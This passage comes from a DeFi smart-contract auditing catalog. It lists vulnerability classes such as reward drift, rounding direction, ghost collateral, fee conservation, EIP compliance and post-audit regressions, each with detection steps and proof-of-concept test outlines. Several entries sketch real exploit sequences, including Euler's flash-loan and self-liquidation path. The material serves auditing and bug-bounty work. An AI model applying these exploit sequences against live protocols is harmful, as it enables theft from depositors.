  If `vault.totalAssets()` still returns `1e24` after sweep, the protocol thinks it has funds it doesn't. Subsequent withdrawals will fail (or steal from other depositors).

---

### E4.2 — Reward Index Drift (rewardPerToken × balance ≠ earned)

- **Finds:** Staking/yield protocols where a user's claimable reward diverges from `balance × (globalIndex - userIndex)`. Root causes: index updated AFTER balance change (should be BEFORE), integer truncation, or userIndex not set on first stake.
- **Where / trigger:** MasterChef-style contracts; any `rewardPerTokenStored`, `accRewardPerShare`, `index`, `rewardIndex` storage pattern. The Tokemak LMPVault finding: `rewardDebt` was updated with raw 18dp amount instead of 36dp (both factors were 18dp), causing user to under-record debt and over-claim. Olympus: same class, different scale mismatch.
- **Edge angle:** The update ORDER bug is the most common and most missed: `balance change → index update` (wrong) vs `index update → balance change` (correct). Reviewers often read the update and think it's fine; the fuzz harness discovers the sequence `stake(1e18) → advance_time → stake(1e18 more) → claim` over-claims vs `advance_time → stake(1e18) → claim`.
- **Detection steps:**
  1. Read `stake()`: does it call `_updateReward(user)` BEFORE updating `_balances[user]`? If AFTER → bug.
  2. Read precision: is `rewardDebt` stored at 18dp or 36dp? `accRewardPerShare` is typically scaled to 1e12 or 1e18; `rewardDebt = balance × accRewardPerShare`. Mismatch = Olympus-class bug.
  3. Ghost invariant: `earned(user) ≈ ghost_userBalance × (ghost_globalIndex - ghost_userStartIndex) / PRECISION`.
  4. Write handler that calls `stake()`, `advanceTime()`, `unstake()`, `claim()` in random orders. Check `claimed ≤ earned`.
- **RUN-IT (PoC):**
  Reference: Tokemak finding https://github.com/sherlock-audit/2023-06-tokemak-judging/issues/819; Olympus: https://github.com/sherlock-audit/2023-02-olympus-judging/issues/161

---

### E4.3 — Gauge Kill / Pause Without Active-Count Decrement → Over-Emission

- **Finds:** Emission rate calculated as `totalEmission / activeGaugeCount` where killing/pausing a gauge doesn't decrement `activeGaugeCount` — surviving gauges emit MORE than intended; reward pool exhausted early.
- **Where / trigger:** Vote-escrow protocols (Curve forks, Velodrome, Aerodrome, Solidly), any multi-gauge emission system. Function names: `killGauge()`, `pauseGauge()`, `deactivatePool()`.
- **Edge angle:** This is NOT a self-harm bug — the victims are LPs in the surviving gauges who receive inflated emissions that drain the reward pool early, AND the DAO that loses emission budget control. The 2024 Velocimeter finding (Sherlock) proved this exact pattern. Low-hunted because reviewers focus on gauge addition, not removal.
- **Detection steps:**
  1. Read `killGauge()` / `pauseGauge()` — does it call a function that decrements `activeGaugeNumber` or similar?
  2. Check `emissionRate()` formula — does it divide by or multiply by `activeGaugeCount`?
  3. Conservation invariant: `sum(gauge.rewardRate for active gauges) == expectedTotalRate`. Kill a gauge; recheck. If sum increased, bug confirmed.
  4. Ghost: `ghost_activeGaugeCount` decremented on kill. Assert `ghost == contract.activeGaugeNumber()`.
- **RUN-IT (PoC):**
  Source: Velocimeter finding https://github.com/sherlock-audit/2024-06-velocimeter-judging/issues/384

---

### E4.4 — Ghost Collateral (Failed-Deposit State Inconsistency → Phantom Borrow)

- **Finds:** After a failed/cancelled deposit into an external protocol (GMX, Aave, etc.), the routing contract updates REAL token balances but leaves INTERNAL accounting unchanged → user can borrow against tokens that don't exist anymore.
- **Where / trigger:** Lending protocols that route collateral through external DeFi (GMX GM tokens, Aave aTokens, Curve LP). Look for two-function pattern: one function EXTRACTS tokens (`sendValueInCollateral()`), another READS value for borrow calculations (`orderValueInCollateral()`). If extraction doesn't update the value-reader's inputs, it's the Abracadabra bug ($12.9M, March 2025).
- **Edge angle:** This class is under-hunted because it requires understanding BOTH the lending protocol AND the external routing contract. Reviewers audit each in isolation. The cross-contract ghost-variable invariant (E1.6) is the ONLY automated approach that catches it.
- **Detection steps:**
  1. Find all functions that remove tokens from the system (transfer out, execute exit, cancel order, fail cleanup).
  2. For each: read whether ALL internal accounting vars are updated: `inputAmount`, `minOut`, order state, position size.
  3. Simulate: call `createOrder() → cancelOrder()` (or `deposit → fail → cancel`). After cancel, check `collateralValue()` returns 0, not original deposit amount.
  4. Borrow after cancel: assert `borrowable(user) == 0` after cancel.
- **RUN-IT (PoC):**
  Source: Full Abracadabra analysis: https://threesigma.xyz/blog/exploit/abracadabra-gmx-defi-exploit-explained; Phylax docs: https://docs.phylax.systems/assertions-book/previous-hacks/abracadabra-gmx-v2-exploit

---

### E4.5 — Rounding-Direction Audit → Systemic Drain or Permanently Locked Funds

- **Finds:** Share↔asset conversions with inverted rounding direction (the rounding favors the user instead of the vault, or vice versa in a way that creates a profitable round-trip); integer division-before-multiplication that silently zeros interest for small borrowers; permanently locked dust that prevents a user from ever fully withdrawing.
- **Where / trigger:** Any `mulDiv`/`/` in share↔asset conversion math. ERC-4626 `deposit/mint/withdraw/redeem`. Fee-split math. Interest calculation: `interestPerPeriod = totalDebt / PERIODS * rate`. High-frequency protocols where per-operation dust accumulates to meaningful value.
- **Edge angle:** Single-operation rounding loss is 1 wei — reviewers dismiss it. The real bug is NOT accumulation over 10,000 loops (detectable by anyone); it is a **single inverted rounding direction** that (a) lets a user round-trip a profit on every call, or (b) ensures the user can never fully exit (permanently locked dust). The direction audit costs 20 minutes and finds what loop-unrolling misses.
- **Detection steps:**
  1. **Rounding-direction audit (primary method):** Enumerate every `mulDiv` / `/` in share↔asset conversion. Tag each call site with its rounding direction. ERC-4626 mandates: `deposit` rounds shares DOWN (protocol keeps dust → favor vault); `withdraw` rounds assets UP from user perspective / DOWN to user such that the protocol never owes more than it has. Equivalently: `previewWithdraw(assets)` must return shares rounded UP. Any call site with the wrong `Rounding` argument is the bug. In OZ `Math.mulDiv`, grep the third argument: `Rounding.Floor` where the invariant requires `Rounding.Ceil` = finding.
  2. **Exact-trigger computation (secondary method — illustrative, not a protocol call; use to SIZE impact once a rounding-direction bug is confirmed by method 1):** Instead of looping 10k×, solve for the worst-case input analytically: `(a / b) * b < a` is maximized when `a mod b = b - 1`, i.e. `a = k*b + (b-1)`. Feed that one value; single-call loss × realistic call-frequency = impact. Write a Halmos check: `check_roundTripNeverProfits(uint256 a)` proving `redeem(deposit(a)) <= a` for ALL a symbolically — a CONFIRMED result, not probabilistic.
  3. **Zero-via-division-first:** For interest formulas of the form `totalDebt / PERIODS * rate`, assert non-zero for `totalDebt = PERIODS - 1` (smallest non-zero value that returns zero after division). Borrowers with small debt get free loans indefinitely.
  4. **Directional-drift loop (tertiary — illustrative, not a protocol call; for accumulated-dust payability sizing only):** Loop N ops with representative amounts; measure total drift. Use only to QUANTIFY impact once a directional bug is already confirmed by method 1 — not as primary detection and not a standalone PoC.
  - **Round-trip profit** (attacker mints then redeems, nets positive due to favorable rounding): attacker ≠ victim, real value drained from vault LPs → payable. MEDIUM/HIGH depending on drain rate.
  - **Permanently locked dust** (user deposits X, `maxWithdraw(user) < X` by design of rounding): victim = user (holds tokens they can never extract), attacker = protocol rounding. Payable — victim is distinct from the party who benefits. Frame as: `assertGe(vault.maxWithdraw(alice), depositAmount - ROUNDING_TOLERANCE)`.
  - **Silent zero interest** (small borrowers pay 0 interest due to div-before-mul): victim = protocol / other depositors who subsidize the free loan. Payable if the `totalDebt < PERIODS` condition is reachable in practice.
- **RUN-IT (PoC):**
  Source: ERC-4626 rounding mandate: https://eips.ethereum.org/EIPS/eip-4626 (§ "Security Considerations"). OZ Math.mulDiv: https://github.com/OpenZeppelin/openzeppelin-contracts/blob/master/contracts/utils/math/Math.sol. Halmos round-trip proof pattern: https://a16zcrypto.com/posts/article/implementing-stateful-invariant-testing-with-halmos/

---

### E4.6 — Silent-Failure → Stale Accounting (Return Value Ignored)

- **Finds:** Functions that call external contracts and ignore the return value (or catch reverts silently), then proceed to update accounting as if the operation succeeded. The external call fails; accounting says it succeeded.
- **Where / trigger:** `token.transfer()` called without `safeTransfer()` (non-reverting ERC-20 like USDT returns false), `try/catch` blocks that swallow the failure path, `call()` low-level calls that ignore return value. The DeltaPrime $69M exploit: `_repayAmount` was not validated against user debt — silent unchecked value.
- **Edge angle:** `safeTransfer` vs `transfer` is now widely checked. EDGE variant: `try/catch` blocks in deposit/withdrawal flows where the catch branch STILL updates accounting. Reviewers assume `try` success = state updated; catch = state not updated. But often both branches update the same state!
- **Detection steps:**
  1. Grep for `try` and `.call{` in the codebase.
  2. For each `try/catch`: read BOTH branches — does the `catch` branch modify any accounting state?
  3. For each `.call{`: check if return value is checked.
  4. Test: make the external call revert (use `vm.mockCallRevert`). Assert that internal accounting did NOT update.
- **RUN-IT (PoC):**
  Source: Abracadabra pattern — `sendValueInCollateral()` removed tokens but didn't update `inputAmount`/`minOut`: https://threesigma.xyz/blog/exploit/abracadabra-gmx-defi-exploit-explained

---

### E4.7 — Fee Accounting Conservation (Protocol Fees + User Receipts = Gross Input)

- **Finds:** Fee splitting that double-counts or under-counts fees; fee paths that bypass the main accounting ledger; fee collection that removes funds from `totalAssets` without notifying the share price.
- **Where / trigger:** Any protocol with a `protocolFee`, `performanceFee`, `managementFee`, or `withdrawalFee`. Especially: fee-on-yield protocols where the fee is taken from yield before adding to `totalAssets`.
- **Edge angle:** Fee bugs are common but the EDGE variant is fee-collection timing: if fees are "accrued" in one tx and "collected" in another, there's a window where `totalAssets` double-counts the fee. Also: fee distribution between multiple recipients (treasury + stakers) where the split doesn't sum to 100%.
- **Detection steps:**
  1. List all fee types and collection paths.
  2. Ghost: `ghost_userReceived + ghost_feeCollected == ghost_grossInput`.
  3. Assert: `totalAssets == ghost_grossInput - ghost_feeCollected` (fees come out of assets, not thin air).
  4. Timing test: call `accrueYield()` → `collectFees()` vs `collectFees()` → `accrueYield()`. Should give same result.
- **RUN-IT (PoC):**

---

### E4.8 — Reward Emission Drift (totalEmitted vs totalClaimable vs totalClaimed Triad)

- **Finds:** Gaps between: (A) rewards actually emitted by the emission schedule, (B) rewards recorded as "claimable" in the protocol, (C) rewards actually paid out. Any A≠B or B≠C creates a pool of orphaned or extra-claimable rewards.
- **Where / trigger:** Gauge-weight voting systems, linear emission vesting, cliff vesting with clawback, epoch-based reward distribution. Especially: protocols that allow governance to change `rewardRate` mid-epoch.
- **Edge angle:** Rate-change-mid-epoch is the under-hunted variant. If `rewardRate` is changed by governance partway through an epoch, and the per-user accrual is calculated as `rate × time` from the last checkpoint, users who haven't checkpointed since before the rate change get the wrong rate. The total minted by the emission contract diverges from the total claimable by users.
- **Detection steps:**
  1. Read `setRewardRate()` / `updateEmissionRate()` — does it checkpoint all users or just update the global rate?
  2. Test: Alice stakes → governance changes rate → Bob stakes → time passes → both claim. Assert `aliceClaimed + bobClaimed ≈ totalEmitted`.
  3. Ghost: `ghost_totalEmitted` (tracked per second × rate) vs `sum(earned(u) for all u)`.
  4. Invariant: `|ghost_totalEmitted - sum(earned)| <= EPSILON` (small rounding tolerance).
- **RUN-IT (PoC):**

---

### E4.9 — Loss-Socialization / First-Redeemer-Advantage

- **Finds:** When a vault strategy incurs a loss, `totalAssets` drops but `totalSupply` is unchanged → the share price drops for ALL holders simultaneously. An implementation that only applies the loss at redemption time (marking each user's position individually rather than recomputing the global share price) allows early redeemers to exit at the pre-loss price while late redeemers absorb the full loss — a structural bank-run invariant violation.
- **Where / trigger:** ERC-4626 vaults with external yield strategies (Yearn, Morpho, Aave-connected vaults), any protocol with `reportLoss()`, `harvest()`, `strategist.realizeProfit()`, or `settle()` functions that decrease `totalAssets`. Also: lending pools with bad-debt where `writeOffBadDebt()` is optional or delayed.
- **Edge angle:** Reviewers check the gain side (share price increases on yield). The LOSS side is under-hunted: if `totalAssets` decrease is NOT reflected immediately in the global share price (e.g., it's deferred to a per-user settlement), early redeemers get a free pass on the loss. This is distinct from E1.3's gain-side ratio break and from E4.1's sweep path — it's a loss-TIMING bug.
- **Detection steps:**
  1. Find every code path that can decrease `totalAssets` (or its underlying): `reportLoss()`, external strategy calling `transfer` out, bad-debt write-off, oracle-repricing of collateral.
  2. Invariant to check: at ANY point in time, `convertToAssets(1e18 shares)` must equal `totalAssets / totalSupply` for ALL users simultaneously. If one user's redemption value is computed from a pre-loss `totalAssets` that has not yet been globally applied, it's the bug.
  3. Test sequence: Alice deposits → Bob deposits → strategy loses 50% (call `reportLoss(50%)`) → Alice redeems immediately → Bob redeems → assert `aliceReceived + bobReceived ≈ totalAssetsAfterLoss` (both ate half the loss, neither exits whole).
  4. Edge: bad-debt write-off in lending. Assert: after `writeOffBadDebt(borrower)`, `totalAssets` drops and ALL depositors' `convertToAssets` reflects the loss immediately (not deferred to individual withdrawals).
- **RUN-IT (PoC):**
  No single large public exploit at scale — structural/latent in custom vault implementations. Comparable pattern: Yearn strategy loss handling (widely analyzed); ERC-4626 security considerations at https://eips.ethereum.org/EIPS/eip-4626.

---

### E4.10 — Streaming / Vesting Conservation (deposited == streamed + withdrawable + remaining)

- **Finds:** Vesting/streaming contracts where `totalDeposited ≠ totalStreamed + totalWithdrawn + totalRemaining`; double-claim across a cliff boundary (user claims before and after cliff, receives both); withdrawal of unvested tokens; rounding that allows last-second extraction of more than was deposited.
- **Where / trigger:** Sablier-style streams, linear/cliff vesting contracts, token-unlock schedules, DAO compensation streams. Functions: `createStream()`, `withdraw()`, `cancel()`, `accelerate()`. Also: protocols that combine streaming with staking (unstaked-yet-streaming tokens double-counted).
- **Edge angle:** Cliff double-claim is the highest-value under-hunted pattern: at the exact cliff timestamp, both the "before cliff" and "after cliff" branches may be reachable in the same block depending on `>=` vs `>` comparison and block timestamp granularity. Reviewers check the formula at one timestamp; the boundary condition is missed.
- **Detection steps:**
  1. Conserved invariant: `stream.deposited == stream.amountStreamed(now) + stream.withdrawable(recipient) + stream.remaining()` at all times. Write as a ghost-var assertion after every handler call.
  2. Ghost: `ghost_deposited`, `ghost_withdrawn`, `ghost_streamed_to_date`. Assert `ghost_deposited == ghost_withdrawn + stream.withdrawable() + stream.remaining()`.
  3. Cliff-boundary test: `vm.warp(cliffTime - 1)` → call `withdraw()` → `vm.warp(cliffTime)` → call `withdraw()` again. Assert total withdrawn ≤ total vested at `cliffTime`.
  4. Cancellation conservation: after `cancel()`, assert `refundedToSender + claimedByRecipient == originalDeposit` (no tokens created or destroyed).
  5. Rounding: `amountStreamed(t)` must be monotonically non-decreasing in `t` — any formula that can decrease (e.g., due to integer division at certain timestamps) is a bug.
- **RUN-IT (PoC):**
  Sablier V2 audits (public, multiple auditors): https://github.com/sablier-labs/audits. No specific single exploit at scale — structural/latent in custom vesting implementations.

---

## Cross-Cutting Notes

**E1 ↔ E4 coupling:** E4 defines WHAT invariants to check; E1 defines HOW to run them. Every E4 child has a corresponding E1 harness pattern. The workflow: define E4 invariants first (before reading protocol code → prevents anchoring), then implement in E1 handler framework.

**Routing note:** the `## ROUTING` table at the top of this catalog maps protocol archetype → recommended methods; beyond the five canonical archetypes (oracle, lending, bridge, proxy, vault) it already includes: `perp DEX → E1 (E1.11) + E4 + E7`; `CDP/stablecoin → E1 (E1.12) + E4 + E8`; `CLMM (v3/v4) → E1 (E1.13) + E4`; `LST/LRT → E1 (E1.14) + E4 + E14`. An agent handed any target with no routing entry defaults to E1.0 (universal derivation) and builds from scratch.

**E4 ↔ E3 overlap (Inconsistent-state):** E4.4 (Ghost Collateral) and E4.6 (Silent Failure) are accounting-specific instances of E3's partial-update pattern. When both E3 and E4 apply, prioritize the E4 harness (quantified $-impact) over the E3 narrative description.

**Cross-ecosystem applicability:**
- E1 harnesses: EVM-primary but handler pattern translates to Clarinet/`remote_data` for Clarity (Stacks), and to Move's `aptos-stdlib::unit-test` framework for Aptos/Sui
- E4.3 (Gauge Kill): identical pattern in CosmWasm gauge contracts (Osmosis, Astroport)
- E4.5 (Rounding-Direction): critical in Soroban where integer math is explicit and `i128` overflow panics; also applies in Rust-based Solana programs where `checked_div` truncation direction matters
- E4.9 (Loss-Socialization): same pattern in rebasing LST tokens (E1.14 overlap — note cross-link)
- E4.10 (Streaming/Vesting): applies in Cosmos SDK vesting module, Solana token-vesting programs, and any protocol that combines vesting with staking (double-count risk)

---

# W2-A4-v2 — E2 (Business-Logic & Doc-vs-Code) + E3 (Inconsistent-State / Partial-Update / Atomicity)

Agent: W2-A4 | Parents covered: E2, E3 | Version: v2 (B3 build pass)

---

## E2 — Business-Logic & Doc-vs-Code / Spec Divergence

**Context:** arXiv 2602.03271 (LogicScan) confirms that the dominant payable bug class on competitive platforms is "code does what it says, but what it says permits exploitable outcomes." Static tools (Slither, Mythril) are structurally weak here — they cannot encode protocol-specific invariants. This is the #1 low-competition surface: most wardens run tools and skip reading docs. MiloTruck's top technique: fetch every EIP/ERC referenced in README/comments, enumerate every MUST/SHALL, verify each against code. He placed 1st in the Biconomy contest (July 2024) by filing 5 HIGH findings, all EIP violations, zero of which were tool-detectable. ([MiloTruck/audits GitHub](https://github.com/MiloTruck/audits), [Biconomy findings](https://github.com/MiloTruck/audits/blob/main/contests/2024-07-biconomy.md))

> **⚠ FLOOR, not ceiling.** Before the children below, run the GENERATOR for THIS target: build the actor × state × most-profitable-deviation matrix from THIS protocol's own rules (whitepaper, NatSpec, official docs site, test suite, prior-audit known-issue lists). E2.0 teaches the method; E2.1–E2.9 are the highest-EV starting points proven on real exploits — NEVER the complete surface. Business-logic bugs are protocol-SPECIFIC and cannot be enumerated: by naming 4 logic-pattern children (E2.4–E2.7) the v1 fossilized the one class that must stay open. A clean child list ≠ a clean method; keep hunting variants not listed here.

---

### E2.0 — Per-Protocol Business-Rule Enumeration (GENERATOR — run this first)

- **Finds:** Protocol-specific logic bugs that no fixed child list can enumerate — liquidation-logic flaws, reward/incentive gaming, order/auction mispricing, slippage/deadline bypass, epoch/cliff off-by-one, governance capture, refund/withdraw logic, whitelist bypass, mechanism-design incentive incompatibility, state-machine step-skipping, and every other deviation that arises from THIS protocol's particular rules. This is the floor method that keeps the class open.
- **Why it must be a GENERATOR:** Business logic is the one class that is inherently un-enumerable. E2.4–E2.7 are four high-EV cells of the actor × state × deviation matrix for historically-exploited protocol shapes — they are starting points, not the universe. A hunter who stops after checking those four patterns misses every protocol-specific rule that does not map to Euler/Abracadabra/Gondi.
- **Step 1 — Extract the rule-set.** Build a flat list of every economic rule the protocol makes. Sources (harvest ALL before moving to Step 2):
  - Whitepaper / tokenomics PDF (algebraic formulas, invariants stated in prose)
  - Official docs site / GitBook / Notion spec (the real canonical spec — often more detailed than README)
  - NatSpec `@dev`, `@notice`, `@return` (unit/scale claims, ordering promises, access guarantees)
  - README / ARCHITECTURE.md (`always`, `never`, `guaranteed`, `invariant:`, `admin can only`)
  - Test suite as spec: every `assert` and `require` in the test suite encodes intended behavior; the un-tested edge of a tested rule is the bug surface
  - Prior-audit reports and "acknowledged / known-issue / won't-fix" lists (tells you exactly what the team believes is safe — fertile ground for post-audit regressions and accepted risks that are actually exploitable)
  - TODO/FIXME/HACK/audit-comment markers in code (developers signpost their own weak spots)
  - Governance forum / DAO proposal descriptions of intended behavior (parameter changes, upgrade rationales)
- **Step 2 — Build the actor × state × deviation matrix.** Enumerate:
  - **Actors:** user (retail), LP/depositor, borrower, liquidator, admin/multisig, relayer/keeper, arbitrageur, attacker-with-flashloan, attacker-as-insider (compromised key)
  - **Lifecycle states:** pre-init, active/normal, paused/emergency, liquidatable (undercollateralized), at-cap (borrow/mint/rate limit hit), settled/expired, post-deadline
  - For each (actor, state) cell: ask **"what is the single most profitable deviation from the intended rule, and what is the ONLY mechanism that stops it?"** If the stopping mechanism has a bypass (alternative entry path, timing window, ordering trick, signed-struct ambiguity, missing check on one code path), it is a finding candidate.
- **Step 3 — Stress each rule adversarially.** For every rule extracted in Step 1:
  - Identify who enforces it (a `require`, a modifier, a check in a helper, an off-chain guardian)
  - Ask: can it be bypassed by (a) calling a different function that reaches the same state change, (b) triggering it from an unexpected state, (c) using a flash loan to transiently satisfy / violate the check, (d) front-running or sandwiching, (e) calling functions in an unexpected order?
  - Specifically test: epoch/cliff transitions (off-by-one at the boundary), cap limits at exactly MAX and MAX+1, liquidation at exactly the health threshold, deposit/withdraw in the same block, zero-amount operations, max-value inputs (type(uint256).max)
- **Step 4 — Victim-gate each candidate.** Apply the standard gate: victim ≠ attacker, real third-party loss, flow actually used on-chain, no privileged-key precondition. If a deviation only harms the actor choosing it (self-harm), it is not payable.
- **Edge angle:** Most hunters either (a) run static tools (miss all business logic) or (b) check the named exploit patterns (miss protocol-specific rules). The matrix approach is the only method that systematically covers protocol-specific surface. On Immunefi programs with $10M+ TVL, a single protocol-specific logic finding is frequently CRITICAL. Low competition because it requires reading docs no tool can parse.
- **Detection steps:** See Steps 1–3 above. Additional mechanical triggers: `grep -n "always\|never\|guaranteed\|invariant\|cannot\|must\|will\|ensures\|only" README.md` to harvest stated invariants; `grep -n "TODO\|FIXME\|HACK\|audit\|@audit\|NOTE:" src/ --include="*.sol"` to find developer-flagged weak spots; diff `git log --oneline --since="<last-audit-date>"` to find post-audit changes that may have regressed invariants (see E2.4).
- **RUN-IT (PoC):** For each rule-violation candidate: write a Foundry fork test that (a) establishes the valid state, (b) performs the adversarial action, (c) asserts the rule is broken, (d) asserts a real third-party suffers loss. The test IS the PoC. For cross-chain protocols or non-EVM: use the appropriate harness (Clarinet + `remote_data` for Clarity/Stacks, `test_scenario` for Move, `soroban-cli` for Soroban). A candidate without a passing RUN-IT is a hypothesis, not a finding.

---

### E2.1 — EIP/ERC Spec Line-by-Line Compliance Diff

- **Finds:** HIGH-severity logic flaws where a contract claims EIP compliance but violates a SHALL/MUST requirement — typically in the execution ordering or signature-content guarantees.
- **Where / trigger:** Any contract whose README, NatSpec, or comments contain "EIP-N" or "ERC-N". Entry points: `supportsInterface`, constructor comments, README compliance tables. Highest yield: EIP-2535 (diamonds), EIP-4337 (account abstraction), EIP-7579/7484 (modular accounts), EIP-1271 (sig validation), EIP-4626 (vaults), ERC-721/1155.
- **Edge angle:** Most wardens grep for reentrancy. Zero wardens systematically fetch the EIP spec PDFs and enumerate requirements. Every EIP compliance claim is a testable specification the devs wrote themselves — and frequently got wrong. MiloTruck filed H-02 through H-05 (4 HIGH findings in one contest) using nothing but this technique. The finding format is also maximally clear to judges: "spec says X, code does Y."
- **Detection steps:**
  1. `grep -rn "EIP-\|ERC-\|eip-\|erc-" . --include="*.sol" --include="*.md"` — collect all claimed standards.
  2. For each standard: fetch the official EIP from `https://eips.ethereum.org/EIPS/eip-N` or the ERC from `https://ercs.ethereum.org/ERCS/erc-N`.
  3. Extract every sentence containing MUST, SHALL, REQUIRED, MUST NOT, SHALL NOT, REQUIRED NOT. Build a checklist.
  4. For each requirement: identify the corresponding function in the contract and read the implementation. Note what the spec says the function MUST do and whether the code does it.
  5. Focus on: (a) what inputs MUST be included in a signature/hash, (b) what order operations MUST occur in, (c) what conditions MUST be checked before another action, (d) what return values/interface functions MUST exist.
  6. `slither . --print erc-conformance` for ERC-20/721/1155 quick miss-catch (complement, not substitute).
  7. File any divergence as a candidate; evaluate impact in step 8.
  8. For each divergence: identify the attack — who can exploit the gap and what do they gain? (Skip if no victim ≠ attacker path.)
- **RUN-IT (PoC):** Foundry fork test. Example for EIP-7579 module-type omission (Biconomy H-02 pattern): `forge test --fork-url $RPC --fork-block-number <PINNED>` with test that calls `installModule(moduleType=1, moduleAddress=maliciousModule, data=...)` where `maliciousModule` passes validation for type=2 (validator) but is registered under type=1 (executor). Assertion: `assertTrue(account.isModuleInstalled(1, maliciousModule))` should revert but does not. For ordering bugs (H-03 pattern): write a test that calls `initNexusWithSingleValidator()` on a registry-aware account and asserts that `registry.isModuleRegistered(account, validator)` is true *before* `installModule` completes — it won't be, proving the registry check happened in the wrong order.

---

### E2.2 — Whitepaper Formula vs. Implementation Algebraic Verification

- **Finds:** MEDIUM-to-HIGH severity divergences between the published whitepaper/mathematical specification and the actual on-chain formula — often producing systematic under/over-accrual of interest, fees, or yields.
- **Where / trigger:** Any protocol with a published whitepaper, tokenomics paper, or spec document. Highest yield: lending protocols (Compound, Aave forks), AMMs (invariant formula), stablecoin mechanisms (mint/redemption formulas), yield aggregators. Look for: `supplyRatePerBlock`, `getBorrowRate`, `getExchangeRate`, `getPrice`, `utilization`, `interestIndex`, `reserveFactor`.
- **Edge angle:** Whitepaper authors describe the mathematical intent; developers implement it. The gap between them is almost never audited because it requires reading a PDF and doing algebra. OpenZeppelin's Compound audit found 4 MEDIUM findings this way (supply rate formula mismatch, simple vs compound interest, scale factor 10e18 vs 1e18, block-time assumption). None were found in the prior audit. Very few wardens download PDFs.
- **Detection steps:**
  1. Download every whitepaper, tokenomics document, and spec PDF referenced in README or docs.
  2. Extract all formulas — write them out algebraically in a scratch doc.
  3. Identify the corresponding Solidity functions (usually named after the formula variable).
  4. Re-derive the formula from the code, step by step. Compare algebraically.
  5. Pay special attention to: (a) what "utilization" means (borrowsPer vs total supply / total borrows), (b) whether the formula compounds or uses simple interest, (c) whether truncation direction matches the spec's stated rounding, (d) whether the period (blocktime assumption) matches target chain.
  6. For any divergence, compute the magnitude: how much does a user over/under-pay over 1 year? Is it dust or material?
  7. Check `blocksPerYear` constants against target chain's actual average block time (EVM mainnet ≈ 12s post-merge, not 15s; BSC ≈ 3s; Polygon ≈ 2s).
- **RUN-IT (PoC):** Foundry fork test computing both the whitepaper formula and the code formula on the same inputs, then asserting they match. Example: `test_supplyRateMatchesWhitepaper()` — feed in `totalBorrows=1e18, totalCash=1e18, reserveFactor=0.1e18`, compute rate via whitepaper formula and via `supplyRatePerBlock()` call, `assertEq(paperRate, codeRate, "formula divergence")`. For blocktime/compound interest divergence: run `accrueInterest()` 100 times with 1-block gaps, assert `borrowBalanceOf(user) == principal * (1 + ratePerBlock)^100` (compound) vs actual `== principal + principal * ratePerBlock * 100` (simple) to expose the compound-vs-simple gap.

---

### E2.3 — NatSpec / Comment Unit and Scale Mismatch

- **Finds:** Cases where NatSpec `@return`, `@param`, or `@dev` tags claim a specific scale, unit, or semantic that the actual implementation does not match — creating incorrect integrations and off-by-magnitude errors.
- **Where / trigger:** Any contract with `@return` tags describing numeric values, especially: return values with named scales ("scaled by 1e18", "in basis points", "percentage mantissa"), parameter descriptions stating bounds ("minimum of X", "must be less than Y"), function descriptions promising specific behavior ("always returns current rate", "guaranteed to revert if...").
- **Edge angle:** Mismatches in NatSpec are nearly never audited because most auditors treat comments as decorative. But when integrators read NatSpec (as they must, since it appears in ABI tooling and Etherscan), they build on wrong assumptions. OZ found: `getBorrowRate()` docs claim "scaled by 10e18" (= 10^19) but actual scale is 1e18 (10^18) — a 10× magnitude error in documentation. They also found `borrowRateMaxMantissa` comment says "0.0005%" but actual value is 0.05% (100× higher). These drive integrator bugs that are exploitable.
- **Detection steps:**
  1. `grep -n "@return\|@param\|@dev\|@notice" src/ --include="*.sol" -A 2` — extract all NatSpec.
  2. For each `@return` or `@param` claiming a numeric scale or unit: identify the actual Solidity expression that produces or consumes it.
  3. Compute the actual scale: trace the arithmetic from the literal through all multiplications and divisions.
  4. Compare claimed vs. actual. Flag any mismatch ≥ 10× as HIGH candidate; any mismatch as MEDIUM.
  5. Also check: function descriptions saying "always" or "guaranteed" — verify the guarantee holds for all code paths (including when `accrueInterest()` hasn't been called recently).
  6. Cross-check: functions described as returning "current" values that actually return stored (stale) values.
- **RUN-IT (PoC):** Foundry fork test that reads the return value and asserts it matches the documented scale: `assertEq(token.getBorrowRate() / 1e18, expectedRateNotScaledBy10)`. For "always current" violations: pin a block, advance via `vm.roll(block + 100)`, call `borrowRatePerBlock()` without first calling `accrueInterest()`, and assert the returned value differs from the rate at the advanced block (proving staleness). The delta IS the exploitable surface for an integrator who trusts the NatSpec.

---

### E2.4 — Post-Audit Change Invariant Regression (The Euler Pattern)

- **Finds:** CRITICAL-severity bugs where a function introduced or modified AFTER the last security audit breaks a protocol-wide invariant that was previously upheld — the classic "fixed one bug, broke global safety."
- **Where / trigger:** Any protocol where: (a) you can identify a date-of-last-audit (in README, changelog, PR), AND (b) files have been modified after that date. Highest yield: functions that touch collateral OR debt balances; functions named `donate*`, `reserve*`, `rescue*`, `sweep*`, `emergency*`; governance parameter updates; any function added via a "patch" PR or "eIP" or "AIP" to fix a previous bug.
- **Edge angle:** Wardens audit the current code; they don't think about what the code meant to preserve from before the audit. The Euler exploit ($197M) exploited `donateToReserves()` — a function added AFTER the last audit as a patch for a different bug. The function was audited in isolation ("does it correctly reduce collateral?") but nobody asked "can a user voluntarily become insolvent while retaining debt?" That question wasn't in the original audit scope. Git history is the oracle.
- **Detection steps:**
  1. Find the last audit date. Check README, `audits/` directory, Immunefi security page, GitHub releases.
  2. `git log --oneline --since="<audit-date>" -- contracts/` to list all post-audit changes.
  3. For each changed function: identify ALL protocol-wide invariants it should preserve. Write them as assertions: `healthScore(user) >= 1`, `totalSupply == sum(allBalances)`, `collateral[user] * CF >= debt[user]`.
  4. Ask: "Can a user intentionally call this function in a way that breaks an invariant that was previously impossible to break?" Focus on adversarial, not accidental, inputs.
  5. Specifically check: does any new function bypass a health/liquidity check that all prior collateral-touching functions respected?
  6. Does the new function call `checkLiquidity()`/`healthCheck()`/`invariantCheck()` at the end? If not, flag immediately.
- **RUN-IT (PoC):** Exact Euler PoC pattern: Foundry fork test at the block before the exploit. `vm.startPrank(attacker)` → flash loan → deposit → mint eToken + dToken → call `donateToReserves(amount)` → assert `euler.healthScore(attacker) < 1e18` (this is the moment the invariant breaks) → call `liquidate(attacker, liquidator)` → assert net profit > 0. The key assertion is `healthScore < 1e18` AFTER the donation — proving voluntary insolvency. [Cyfrin Euler analysis](https://www.cyfrin.io/blog/how-did-the-euler-finance-hack-happen-hack-analysis)

---

### E2.5 — Voluntarily-Insolvent Self-Trigger: Adversarial Sequence Model

- **Finds:** Logic flaws where an attacker CAN deliberately engineer a state that is "insolvent" or "invalid" FOR THEMSELVES to trigger a liquidation discount or bypass a guard that only fires on adverse states.
